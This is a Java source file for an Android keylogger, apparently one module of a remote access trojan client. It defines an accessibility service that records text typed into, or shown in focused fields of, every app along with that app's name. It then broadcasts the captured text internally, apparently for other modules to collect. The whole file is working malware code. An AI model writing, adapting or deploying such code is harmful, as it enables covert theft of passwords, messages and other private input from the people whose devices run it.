package com.verrat.client.modules;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;
import android.util.Log;
import org.json.JSONObject;

/**
 * Accessibility service that captures text changes (keylog).
 * Activated when user grants Accessibility permission.
 */
public class KeyloggerService extends AccessibilityService {

    private static final String TAG    = "KeyloggerService";
    public  static final String ACTION = "com.verrat.client.KEYLOG";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
            event.getEventType() == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            try {
                CharSequence text = event.getText().isEmpty()
                    ? null : event.getText().get(0);
                if (text == null || text.length() == 0) return;

                String packageName = event.getPackageName() != null
                    ? event.getPackageName().toString() : "";

                JSONObject obj = new JSONObject();
                obj.put("app",  packageName);
                obj.put("text", text.toString());

                Intent broadcast = new Intent(ACTION);
                broadcast.putExtra("data", obj.toString());
                sendBroadcast(broadcast);
            } catch (Exception e) {
                Log.e(TAG, "onAccessibilityEvent: " + e.getMessage());
            }
        }
    }

    @Override
    public void onInterrupt() {}
}
